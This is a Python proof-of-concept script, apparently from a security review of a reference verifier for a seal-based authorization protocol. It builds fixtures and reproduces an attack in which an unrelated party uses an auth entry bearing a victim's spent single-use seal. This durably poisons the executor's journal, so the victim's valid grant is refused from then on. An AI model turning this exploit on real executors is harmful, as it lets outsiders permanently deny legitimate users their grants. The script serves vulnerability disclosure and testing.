#!/usr/bin/env python3
"""
PoC NR-03 — Third-party `seal`-subject closure poisoning permanently kills a legitimately
consumed `single_use` grant (cross-feature: `sets.auth` entry seals x SPEC-06 §4 Step 6d x
SPEC-02 §6.2 single-use state machine).

Mechanics
  * A `single_use` grant is CONSUMED by the grantee spending its `single_use_1_of_2` seal through
    branch 0 with `OP_RETURN 0x11` — for this one seal a spent outpoint is the success path
    (`evaluate_single_use_seal` -> `ready_once`), and the legitimate flow writes only
    `grant`-subject closures.
  * Every salted set-entry seal check (`_verify_salted_set_entry_proof`, `verify_set_entry`) calls
    the REVOCABLE `evaluate_seal(entry.seal, closure_subject={"subject_kind": "seal", outpoint})`
    on a presenter-chosen outpoint + ScriptPolicy and durably journals `SEAL_SPENT` for that raw
    outpoint as soon as it is spent.
  * `_verify_backing_grant_chain` Step 6 refuses `SEAL_SPENT` for ANY grant in `proof_path`
    whose `revocation.seal` outpoint has a `seal`-subject closure — regardless of
    `revocation.kind`.

Attack (needs only an attacker-owned name; no key of the victim, issuer or executor)
  1. Victim broadcasts `T_use` (branch 0 + `0x11`). The witness script reveals both seal keys, so
     the `single_use_1_of_2` ScriptPolicy is public on chain (it is also in the grant).
  2. Before the victim's invocation is admitted (it must wait for `T_use` to reach
     `max(min_depth, operator_min_depth)` confirmations — at least one block), the attacker asks
     the executor for an auth challenge and answers it in named mode with an `AuthEntry` from the
     attacker's OWN `sets.auth` whose `seal` is the victim's seal outpoint + policy.
     The attacker's login is refused `SEAL_SPENT` — and the executor's journal now holds a durable
     `seal:<victim outpoint>` closure.
  3. The victim's perfectly valid invocation is refused `SEAL_SPENT`, forever (durable closure,
     restart-replayed), although `T_use` committed exactly this invocation.

Exit status: 0 iff the control admits and the poisoned run refuses SEAL_SPENT.
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "tools"))

import build_refusal_matrix as rm  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GENESIS = rm.GENESIS_MAIN
SERVICE = "id/mail-host-a"
MALLORY = "id/mallory"


def _h32(label: str) -> str:
    return sl.sha256(f"poc-nr03:{label}".encode("utf-8")).hex()


def _kp(label: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-nr03-{label}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def build() -> dict[str, Any]:
    fx = rm._base_invocation_fixture()
    chain = fx["chain"]

    # --- Victim: ordinary single-use grant, consumed on chain by the grantee (branch 0 + 0x11) ---
    su_pol = {
        "keys": {"grantee": _kp("su-grantee")["comp"], "issuer": _kp("su-issuer")["comp"]},
        "kind": "branch",
        "template": "single_use_1_of_2",
    }
    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp["revocation"]["kind"] = "single_use"
    gp["revocation"]["seal"]["script_policy"] = su_pol
    rm._reanchor_grant(fx, gp)
    seal = gp["revocation"]["seal"]
    use_txid = _h32("victim-use-tx")
    chain["txs"][seal["txid"]]["outputs"][str(seal["vout"])] = {
        "script_pubkey_hex": sl.compile_script_policy(su_pol)[0].hex(),
        "spent_by_txid": use_txid,
    }
    chain["txs"][use_txid] = {
        "confirmed_height": 750006,
        "inputs": [sv.make_single_use_spend_input(seal, 0)],
        "opreturn_hex": sl.encode_opreturn(0x11, sl.content_addr(fx["invocation"])).hex(),
        "outputs": {},
    }

    # --- Attacker: own name, own manifest, own sets.auth entry whose `seal` is the VICTIM's seal ---
    m_own = _kp("mallory-owner")
    m_auth = _kp("mallory-auth")
    m_pol = {"kind": "key", "pk": m_own["comp"]}
    m_reg = {"txid": _h32("mallory-reg"), "vout": 0}
    ahead, aproofs = rm.make_salted_auth_set(
        MALLORY,
        [{"key": m_auth["xonly"], "label": "poison", "seal": copy.deepcopy(seal)}],
        salt_prefix="poc-nr03",
    )
    m_man = rm.bind_sets_manifest(chain, MALLORY, m_pol, m_reg, auth_head=ahead)
    return {
        "fx": fx,
        "use_txid": use_txid,
        "seal": seal,
        "m_auth": m_auth,
        "m_man": m_man,
        "m_proof": aproofs[0],
    }


def new_verifier() -> sv.Tier1Verifier:
    return sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        operator_min_depth=1,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=None,
    )


def victim_invokes(ctx: dict[str, Any], journal: sv.FencedJournal) -> sv.VerifierResult:
    fx = ctx["fx"]
    return new_verifier().verify_invocation(
        fx["invocation"],
        copy.deepcopy(fx["bundle"]),
        sv.ChainView(copy.deepcopy(fx["chain"])),
        journal,
        fx["executor_cfg"],
        use_txid=ctx["use_txid"],
        actual_message_meta=fx["actual_message_meta"],
    )


def attacker_auth_challenge(ctx: dict[str, Any], journal: sv.FencedJournal, nonce: str) -> sv.VerifierResult:
    fx = ctx["fx"]
    rec = journal.auth_nonces[nonce]
    p = {
        "auth_alg": "bip340",
        "auth_pubkey": ctx["m_auth"]["xonly"],
        "expires_at": rec["expires_at"],
        "genesis": GENESIS,
        "issued_at": rec["issued_at"],
        "name": MALLORY,
        "network": "main",
        "nonce": nonce,
        "service_id": SERVICE,
        "type": "seallink-auth-challenge/1",
    }
    return new_verifier().verify_auth_challenge(
        sl.sign_envelope(p, [ctx["m_auth"]["sk"]]),
        sv.ChainView(copy.deepcopy(fx["chain"])),
        journal,
        SERVICE,
        {sl.content_addr(ctx["m_man"]): ctx["m_man"]},
        auth_proof=ctx["m_proof"],
    )


def executor_journal(ctx: dict[str, Any], label: str) -> tuple[sv.FencedJournal, str]:
    """The executor's single FencedJournal, holding one service-issued auth challenge nonce (anyone may request one)."""
    now = ctx["fx"]["chain"]["now"]
    nonce = _h32(f"challenge-nonce:{label}")
    j = sv.FencedJournal.from_dict({
        "journal_id": _h32(f"executor-journal:{label}"),
        "auth_nonces": {nonce: {"used": False, "service_id": SERVICE, "issued_at": now - 10, "expires_at": now + 60}},
    })
    return j, nonce


def main() -> int:
    ctx = build()
    seal_subj = {"outpoint": {"txid": ctx["seal"]["txid"], "vout": ctx["seal"]["vout"]}, "subject_kind": "seal"}

    print("== Control: consumed single-use grant, untouched executor journal ==")
    j0, _ = executor_journal(ctx, "control")
    r0 = victim_invokes(ctx, j0)
    print(f"  victim invocation                         -> {r0.refusal_code or r0.verdict} (outcome={r0.outcome}, single_use={r0.details.get('single_use')})")

    print("== Attack: attacker 'logs in' with an AuthEntry sealed by the victim's (already spent) seal ==")
    j1, nonce = executor_journal(ctx, "attack")
    ra = attacker_auth_challenge(ctx, j1, nonce)
    poisoned = j1.lookup_closure(seal_subj)
    print(f"  attacker auth-challenge (named mode)      -> {ra.refusal_code or ra.verdict}")
    print(f"  executor journal seal-subject closure     -> {None if poisoned is None else poisoned.get('cause')} for {ctx['seal']['txid'][:16]}…:{ctx['seal']['vout']}")
    r1 = victim_invokes(ctx, j1)
    print(f"  victim invocation (same valid T_use/0x11) -> {r1.refusal_code or r1.verdict}")

    ok = (
        r0.verdict == "ADMIT"
        and ra.refusal_code == "SEAL_SPENT"
        and poisoned is not None
        and r1.verdict == "REFUSE"
        and r1.refusal_code == "SEAL_SPENT"
    )
    print()
    if ok:
        print("VULNERABLE: an unrelated party durably closed a correctly consumed single-use grant at this executor.")
        return 0
    print("NOT REPRODUCED")
    return 1


if __name__ == "__main__":
    sys.exit(main())
